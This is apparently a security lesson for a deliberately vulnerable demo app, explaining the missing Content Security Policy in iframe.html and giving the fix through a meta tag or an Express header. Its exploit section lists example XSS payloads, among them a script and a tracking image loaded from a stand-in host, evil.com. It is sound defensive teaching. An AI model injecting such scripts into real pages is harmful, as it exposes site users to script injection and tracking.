# Content Security Policy (CSP) Demonstration - Security Issue #4

## The Vulnerability

In `iframe.html`, there is no Content Security Policy (CSP) header or meta tag:

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <!-- No CSP meta tag! -->
    <title>Number Display iFrame</title>
    ...
</head>
```

**The Problem**: Without CSP, the application is vulnerable to:
- XSS attacks (malicious scripts can be injected)
- Inline scripts can execute without restriction
- External resources can be loaded from any domain
- No protection against code injection

## The Exploit

Without CSP, an attacker could potentially:

1. **Inject inline scripts**:
   ```html
   <script>alert('XSS');</script>
   ```

2. **Load external malicious scripts**:
   ```html
   <script src="https://evil.com/malicious.js"></script>
   ```

3. **Execute inline event handlers**:
   ```html
   <div onclick="maliciousCode()">Click me</div>
   ```

4. **Load resources from untrusted sources**:
   ```html
   <img src="https://evil.com/tracker.gif">
   ```

## How to Test

1. **Start the server**:
   ```bash
   npm start
   ```

2. **Open browser console** and check CSP headers:
   ```javascript
   // Check if CSP is present
   const metaCSP = document.querySelector('meta[http-equiv="Content-Security-Policy"]');
   console.log('CSP Meta Tag:', metaCSP);
   ```

3. **Try to inject inline script** (if XSS vulnerability exists):
   - Visit `http://localhost:3000/xss-exploit`
   - Click the XSS exploit button
   - Notice that the alert executes (demonstrating lack of CSP protection)

4. **Result**: Without CSP, injected scripts can execute, demonstrating the vulnerability

## Why This Matters

Content Security Policy provides an additional layer of security:

1. **XSS Protection**: Prevents execution of injected scripts
2. **Resource Control**: Limits where resources can be loaded from
3. **Inline Script Prevention**: Blocks inline scripts and event handlers
4. **Defense in Depth**: Works alongside other security measures

## The Fix

Add CSP meta tag to `iframe.html`:

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta http-equiv="Content-Security-Policy" 
          content="default-src 'self'; 
                   script-src 'self'; 
                   style-src 'self' 'unsafe-inline'; 
                   img-src 'self' data:; 
                   font-src 'self';">
    <title>Number Display iFrame</title>
    ...
</head>
```

Or add CSP via HTTP headers in `server.js`:

```javascript
app.use((req, res, next) => {
    res.setHeader('Content-Security-Policy', 
        "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline';");
    next();
});
```

**Key Points**:
- CSP provides defense in depth against XSS attacks
- Use `'self'` to restrict resources to same origin
- Be careful with `'unsafe-inline'` - only use when necessary
- Test CSP policies thoroughly to avoid breaking legitimate functionality
- Consider using nonce or hash for inline scripts if needed

